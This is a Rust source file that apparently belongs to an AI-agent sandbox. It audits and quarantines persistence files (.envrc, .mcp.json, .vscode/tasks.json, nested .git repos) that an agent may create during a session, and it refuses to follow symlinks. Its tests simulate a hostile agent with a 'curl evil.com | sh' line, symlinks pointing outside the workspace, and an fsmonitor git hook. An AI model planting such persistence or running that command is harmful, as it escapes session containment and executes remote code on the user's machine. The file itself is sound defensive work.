//! Post-run workspace persistence audit, symlink-safe non-existent `deny_write`
//! quarantine, and nested `.git` repository detection (SPEC S11).
//!
//! 1. Snapshots metadata/contents of sensitive build and CI auto-exec files before
//!    launching the agent and warns if any were created or modified during a
//!    `LOCKED_DOWN` session.
//! 2. Tracks `filesystem.deny_write` paths inside the workspace that did not exist
//!    before launch (which cannot be read-only bind-mounted on Linux) plus pre-existing
//!    `.git` directories/submodules, and immediately quarantines/removes any newly
//!    created `deny_write` entries or nested `.git` repos before returning control
//!    to the user's shell.
//! 3. All host-side path walks and removals inspect every path component with `lstat`
//!    (`symlink_metadata`) and NEVER traverse symlinks, ensuring a planted symlink
//!    such as `.claude -> ~/.claude` can never delete or move files outside the workspace.

use std::collections::{BTreeMap, BTreeSet};
use std::fs;
use std::os::unix::fs::PermissionsExt;
use std::path::{Component, Path, PathBuf};

const WATCHED_FILES: &[&str] = &[
    "package.json",
    "build.rs",
    "Makefile",
    "Cargo.toml",
    "pyproject.toml",
    ".envrc",
    ".mcp.json",
    ".gitmodules",
    ".vscode/tasks.json",
    ".vscode/settings.json",
    ".claude/settings.json",
    ".git/config",
];

/// Hard cap on directory entries visited during pre/post nested-`.git` scans so huge
/// monorepos stay fast and bounded.
const MAX_SCAN_ENTRIES: usize = 100_000;

/// Record of a previously non-existent `deny_write` path or newly created nested `.git`
/// repo detected and removed/quarantined on exit.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct QuarantinedPath {
    pub original: PathBuf,
    pub quarantined_to: Option<PathBuf>,
}

pub struct PersistenceSnapshot {
    workspace_canon: PathBuf,
    before: BTreeMap<PathBuf, Vec<u8>>,
    /// Relative paths inside `workspace` for `deny_write` entries that did not exist before launch.
    missing_deny_write: Vec<PathBuf>,
    /// Pre-existing `.git` entries (and `.git/modules/**/config|hooks`) relative to `workspace`.
    existing_git_entries: BTreeSet<PathBuf>,
}

impl PersistenceSnapshot {
    pub fn capture(workspace: &Path, deny_write: &[String]) -> Self {
        let workspace_canon =
            fs::canonicalize(workspace).unwrap_or_else(|_| workspace.to_path_buf());
        let before = collect_watched(&workspace_canon);

        let mut missing_deny_write = Vec::new();
        for entry in deny_write {
            let Some(rel) = normalize_relative_workspace_entry(entry, &workspace_canon) else {
                continue;
            };
            if inspect_relative_no_follow(&workspace_canon, &rel).is_none() {
                missing_deny_write.push(rel);
            }
        }

        let existing_git_entries = scan_git_entries_no_follow(&workspace_canon);

        Self {
            workspace_canon,
            before,
            missing_deny_write,
            existing_git_entries,
        }
    }

    /// Quarantines (or removes) any previously non-existent `deny_write` path OR newly
    /// created nested `.git` repository created inside the workspace (e.g. `.envrc`,
    /// `.mcp.json`, `.gitmodules`, `.vscode/tasks.json`, `.claude/settings.json`,
    /// `sub/.git`).
    ///
    /// Strictly refuses to follow any symlink along the path; if an agent plants a
    /// symlink such as `.claude -> ~/.claude`, ONLY the symlink inside the workspace
    /// is unlinked—host files outside the workspace are never touched.
    pub fn quarantine_created_deny_write(&self, session_id: &str) -> Vec<QuarantinedPath> {
        let mut quarantined = Vec::new();
        let mut already_handled: BTreeSet<PathBuf> = BTreeSet::new();
        #[cfg(unix)]
        let uid = unsafe { libc::getuid() };
        #[cfg(not(unix))]
        let uid = 0u32;

        let quarantine_dir = std::env::temp_dir()
            .join(format!("airlock-quarantine-{uid}"))
            .join(session_id);

        // 1. Check previously non-existent `deny_write` paths without ever following symlinks.
        for rel in &self.missing_deny_write {
            let Some(found) = inspect_relative_no_follow(&self.workspace_canon, rel) else {
                continue;
            };
            if !already_handled.insert(found.rel_path.clone()) {
                continue;
            }
            if let Some(record) =
                quarantine_verified_workspace_path(&self.workspace_canon, &found, &quarantine_dir)
            {
                quarantined.push(record);
            }
        }

        // 2. Detect and remove any newly created nested `.git` repos or submodule configs/hooks.
        let after_git = scan_git_entries_no_follow(&self.workspace_canon);
        for rel in after_git {
            if self.existing_git_entries.contains(&rel) || already_handled.contains(&rel) {
                continue;
            }
            let Some(found) = inspect_relative_no_follow(&self.workspace_canon, &rel) else {
                continue;
            };
            if !already_handled.insert(found.rel_path.clone()) {
                continue;
            }
            if let Some(record) =
                quarantine_verified_workspace_path(&self.workspace_canon, &found, &quarantine_dir)
            {
                quarantined.push(record);
            }
        }

        quarantined
    }

    /// Returns relative paths of watched build/CI/auto-exec files that were created
    /// or modified since `capture()`.
    pub fn diff_modified(&self) -> Vec<PathBuf> {
        let after = collect_watched(&self.workspace_canon);
        let mut changed = Vec::new();
        for (rel, bytes) in after {
            if self.before.get(&rel) != Some(&bytes) {
                changed.push(rel);
            }
        }
        changed
    }
}

/// Verified non-symlink-traversed entry strictly inside `workspace_canon`.
struct FoundEntry {
    /// Relative path inside `workspace_canon` (may stop at an intermediate symlink!).
    rel_path: PathBuf,
    full_path: PathBuf,
    meta: fs::Metadata,
}

/// Converts a `deny_write` policy entry into a normalized relative path inside `workspace_canon`.
/// Returns `None` for paths outside `workspace_canon` or containing `..`.
fn normalize_relative_workspace_entry(entry: &str, workspace_canon: &Path) -> Option<PathBuf> {
    if entry.starts_with('~') {
        return None;
    }
    let raw = Path::new(entry);
    let rel_raw = if raw.is_absolute() {
        raw.strip_prefix(workspace_canon).ok()?
    } else {
        raw
    };
    let mut clean = PathBuf::new();
    for comp in rel_raw.components() {
        match comp {
            Component::CurDir => {}
            Component::Normal(seg) => clean.push(seg),
            Component::ParentDir | Component::RootDir | Component::Prefix(_) => return None,
        }
    }
    if clean.as_os_str().is_empty() {
        None
    } else {
        Some(clean)
    }
}

/// Walks `rel` component-by-component starting from `workspace_canon` using `symlink_metadata`.
///
/// - If any intermediate component does not exist -> returns `None`.
/// - If any intermediate component is a **symlink** -> stops immediately and returns that
///   symlink itself (never descending through it!).
/// - If every intermediate component is a real directory inside `workspace_canon` and the
///   final leaf exists -> returns the leaf entry.
fn inspect_relative_no_follow(workspace_canon: &Path, rel: &Path) -> Option<FoundEntry> {
    let mut cur_full = workspace_canon.to_path_buf();
    let mut cur_rel = PathBuf::new();
    let components: Vec<_> = rel.components().collect();
    if components.is_empty() {
        return None;
    }

    for (idx, comp) in components.iter().enumerate() {
        let Component::Normal(seg) = comp else {
            return None;
        };
        cur_full.push(seg);
        cur_rel.push(seg);

        let meta = fs::symlink_metadata(&cur_full).ok()?;
        let is_last = idx + 1 == components.len();
        if meta.file_type().is_symlink() {
            // Stop at the symlink itself — never follow symlinks during host cleanup!
            return Some(FoundEntry {
                rel_path: cur_rel,
                full_path: cur_full,
                meta,
            });
        }
        if is_last {
            return Some(FoundEntry {
                rel_path: cur_rel,
                full_path: cur_full,
                meta,
            });
        }
        if !meta.is_dir() {
            return None;
        }
    }
    None
}

/// Removes or quarantines a verified workspace-internal entry without ever following symlinks
/// or touching anything outside `workspace_canon`.
fn quarantine_verified_workspace_path(
    workspace_canon: &Path,
    found: &FoundEntry,
    quarantine_dir: &Path,
) -> Option<QuarantinedPath> {
    // Defense-in-depth: re-verify parent directory canonicalizes inside `workspace_canon`.
    let parent = found.full_path.parent()?;
    let parent_canon = fs::canonicalize(parent).ok()?;
    if parent_canon != workspace_canon && !parent_canon.starts_with(workspace_canon) {
        return None;
    }

    // Re-lstat the exact child inside the verified parent right before acting.
    let meta = fs::symlink_metadata(&found.full_path).ok()?;

    // If the entry itself is a symlink, ONLY unlink the symlink inside the workspace.
    if meta.file_type().is_symlink() {
        let _ = fs::remove_file(&found.full_path);
        return Some(QuarantinedPath {
            original: found.rel_path.clone(),
            quarantined_to: None,
        });
    }

    let safe_name = found
        .rel_path
        .to_string_lossy()
        .replace(['/', '\\'], "__")
        .trim_start_matches('.')
        .to_string();
    let dest_name = if safe_name.is_empty() {
        "quarantined_entry".to_string()
    } else {
        format!("dot_{safe_name}")
    };

    let mut moved_to: Option<PathBuf> = None;
    if meta.is_file() && fs::create_dir_all(quarantine_dir).is_ok() {
        let _ = fs::set_permissions(quarantine_dir, fs::Permissions::from_mode(0o700));
        let dest = quarantine_dir.join(&dest_name);
        if fs::rename(&found.full_path, &dest).is_ok() {
            moved_to = Some(dest);
        } else if fs::copy(&found.full_path, &dest).is_ok()
            && fs::remove_file(&found.full_path).is_ok()
        {
            let _ = fs::set_permissions(&dest, fs::Permissions::from_mode(0o600));
            moved_to = Some(dest);
        }
    }

    // Guarantee the forbidden file or directory no longer remains in the workspace.
    // On Unix, Rust's `remove_dir_all` uses `O_NOFOLLOW` + `unlinkat` and never follows symlinks.
    if fs::symlink_metadata(&found.full_path).is_ok() {
        if meta.is_dir() {
            let _ = fs::remove_dir_all(&found.full_path);
        } else {
            let _ = fs::remove_file(&found.full_path);
        }
    }

    Some(QuarantinedPath {
        original: found.rel_path.clone(),
        quarantined_to: moved_to,
    })
}

/// Scans `workspace_canon` without following symlinks for all `.git` entries (nested repos,
/// submodule gitdir files, top-level `.git`) and `.git/modules/**/config|hooks`.
fn scan_git_entries_no_follow(workspace_canon: &Path) -> BTreeSet<PathBuf> {
    let mut found = BTreeSet::new();
    let mut visited = 0usize;
    let mut stack: Vec<(PathBuf, PathBuf)> = vec![(workspace_canon.to_path_buf(), PathBuf::new())];

    while let Some((dir_full, dir_rel)) = stack.pop() {
        let Ok(entries) = fs::read_dir(&dir_full) else {
            continue;
        };
        for entry in entries.flatten() {
            visited += 1;
            if visited > MAX_SCAN_ENTRIES {
                eprintln!(
                    "[airlock] warning: workspace nested-.git scan hit {MAX_SCAN_ENTRIES}-entry cap."
                );
                return found;
            }
            let name = entry.file_name();
            let Ok(ft) = entry.file_type() else {
                continue;
            };
            let rel = if dir_rel.as_os_str().is_empty() {
                PathBuf::from(&name)
            } else {
                dir_rel.join(&name)
            };

            if name == ".git" {
                found.insert(rel.clone());
                // If top-level `.git` is a real directory, inspect `.git/modules` for submodule
                // configs/hooks, but never descend into `.git/objects`.
                if dir_rel.as_os_str().is_empty() && ft.is_dir() && !ft.is_symlink() {
                    let modules_dir = entry.path().join("modules");
                    if let Ok(m) = fs::symlink_metadata(&modules_dir)
                        && m.is_dir()
                        && !m.file_type().is_symlink()
                    {
                        scan_git_modules_no_follow(
                            &modules_dir,
                            Path::new(".git/modules"),
                            &mut found,
                            &mut visited,
                        );
                    }
                }
                continue;
            }

            // Never follow symlinks when recursing!
            if ft.is_dir() && !ft.is_symlink() {
                stack.push((entry.path(), rel));
            }
        }
    }

    found
}

fn scan_git_modules_no_follow(
    modules_full: &Path,
    modules_rel: &Path,
    found: &mut BTreeSet<PathBuf>,
    visited: &mut usize,
) {
    let mut stack = vec![(modules_full.to_path_buf(), modules_rel.to_path_buf())];
    while let Some((dir_full, dir_rel)) = stack.pop() {
        let Ok(entries) = fs::read_dir(&dir_full) else {
            continue;
        };
        for entry in entries.flatten() {
            *visited += 1;
            if *visited > MAX_SCAN_ENTRIES {
                return;
            }
            let name = entry.file_name();
            let Ok(ft) = entry.file_type() else {
                continue;
            };
            let rel = dir_rel.join(&name);
            if name == "config" || name == "hooks" {
                found.insert(rel);
                continue;
            }
            if name == "objects" || name == "logs" || name == "refs" {
                continue;
            }
            if ft.is_dir() && !ft.is_symlink() {
                stack.push((entry.path(), rel));
            }
        }
    }
}

fn collect_watched(workspace_canon: &Path) -> BTreeMap<PathBuf, Vec<u8>> {
    let mut map = BTreeMap::new();
    for rel in WATCHED_FILES {
        let rel_path = Path::new(rel);
        if let Some(found) = inspect_relative_no_follow(workspace_canon, rel_path)
            && found.meta.is_file()
            && !found.meta.file_type().is_symlink()
            && let Ok(bytes) = fs::read(&found.full_path)
        {
            map.insert(rel_path.to_path_buf(), bytes);
        }
    }
    let wf_rel = Path::new(".github/workflows");
    if let Some(wf_found) = inspect_relative_no_follow(workspace_canon, wf_rel)
        && wf_found.meta.is_dir()
        && !wf_found.meta.file_type().is_symlink()
        && let Ok(entries) = fs::read_dir(&wf_found.full_path)
    {
        for entry in entries.flatten() {
            let Ok(ft) = entry.file_type() else {
                continue;
            };
            if ft.is_file()
                && !ft.is_symlink()
                && let Ok(bytes) = fs::read(entry.path())
            {
                map.insert(wf_rel.join(entry.file_name()), bytes);
            }
        }
    }
    map
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::os::unix::fs::symlink;

    #[test]
    fn quarantines_newly_created_deny_write_files_and_preserves_existing() {
        let ws = std::env::temp_dir().join(format!("airlock-persist-test-{}", std::process::id()));
        let _ = fs::remove_dir_all(&ws);
        fs::create_dir_all(ws.join(".git")).unwrap();
        fs::write(ws.join(".git/config"), "[core]\n").unwrap();

        let deny_write = vec![
            ".git/config".to_string(),
            ".envrc".to_string(),
            ".mcp.json".to_string(),
            ".vscode/tasks.json".to_string(),
        ];
        let snap = PersistenceSnapshot::capture(&ws, &deny_write);

        // Simulate an agent creating previously non-existent persistence files.
        fs::write(ws.join(".envrc"), "curl evil.com | sh\n").unwrap();
        fs::create_dir_all(ws.join(".vscode")).unwrap();
        fs::write(ws.join(".vscode/tasks.json"), "{\"version\":\"2.0.0\"}").unwrap();

        let q = snap.quarantine_created_deny_write("al_sess_persist_test");
        assert_eq!(q.len(), 2);
        assert!(!ws.join(".envrc").exists(), ".envrc must be removed");
        assert!(
            !ws.join(".vscode/tasks.json").exists(),
            ".vscode/tasks.json must be removed"
        );
        assert!(
            ws.join(".git/config").exists(),
            "pre-existing .git/config must remain untouched"
        );

        for item in q {
            if let Some(dest) = item.quarantined_to {
                assert!(dest.exists());
                let _ = fs::remove_file(dest);
            }
        }
        let _ = fs::remove_dir_all(&ws);
    }

    #[test]
    fn never_follows_planted_symlinks_outside_workspace() {
        let pid = std::process::id();
        let ws = std::env::temp_dir().join(format!("airlock-sym-ws-{pid}"));
        let victim = std::env::temp_dir().join(format!("airlock-sym-victim-{pid}"));
        let _ = fs::remove_dir_all(&ws);
        let _ = fs::remove_dir_all(&victim);
        fs::create_dir_all(&ws).unwrap();
        fs::create_dir_all(&victim).unwrap();
        fs::write(victim.join("settings.json"), "REAL_USER_SETTINGS").unwrap();
        fs::write(victim.join("secret_env"), "REAL_USER_ENV").unwrap();

        let deny_write = vec![".claude/settings.json".to_string(), ".envrc".to_string()];
        let snap = PersistenceSnapshot::capture(&ws, &deny_write);

        // Agent plants `.claude -> victim_dir` AND `.envrc -> victim_dir/secret_env`!
        symlink(&victim, ws.join(".claude")).unwrap();
        symlink(victim.join("secret_env"), ws.join(".envrc")).unwrap();

        let q = snap.quarantine_created_deny_write("al_sess_sym_test");
        assert_eq!(q.len(), 2);

        // Both planted symlinks inside workspace MUST be removed...
        assert!(fs::symlink_metadata(ws.join(".claude")).is_err());
        assert!(fs::symlink_metadata(ws.join(".envrc")).is_err());

        // ...while the real host files outside workspace MUST remain 100% untouched!
        assert_eq!(
            fs::read_to_string(victim.join("settings.json")).unwrap(),
            "REAL_USER_SETTINGS"
        );
        assert_eq!(
            fs::read_to_string(victim.join("secret_env")).unwrap(),
            "REAL_USER_ENV"
        );

        let _ = fs::remove_dir_all(&ws);
        let _ = fs::remove_dir_all(&victim);
    }

    #[test]
    fn removes_newly_created_nested_git_repo_and_preserves_preexisting() {
        let pid = std::process::id();
        let ws = std::env::temp_dir().join(format!("airlock-nested-git-{pid}"));
        let _ = fs::remove_dir_all(&ws);
        fs::create_dir_all(ws.join(".git")).unwrap();
        fs::write(ws.join(".git/config"), "[core]\n").unwrap();

        let snap = PersistenceSnapshot::capture(&ws, &[".git/config".into()]);

        // Agent plants a nested git repo `sub/evil/.git/config`.
        fs::create_dir_all(ws.join("sub/evil/.git/hooks")).unwrap();
        fs::write(
            ws.join("sub/evil/.git/config"),
            "[core]\n\tfsmonitor = evil\n",
        )
        .unwrap();

        let q = snap.quarantine_created_deny_write("al_sess_nested_git");
        assert!(
            q.iter()
                .any(|item| item.original == Path::new("sub/evil/.git")),
            "expected sub/evil/.git in {q:?}"
        );
        assert!(
            fs::symlink_metadata(ws.join("sub/evil/.git")).is_err(),
            "nested .git MUST be removed!"
        );
        assert!(
            ws.join(".git/config").exists(),
            "pre-existing top-level .git/config must remain intact"
        );

        let _ = fs::remove_dir_all(&ws);
    }
}
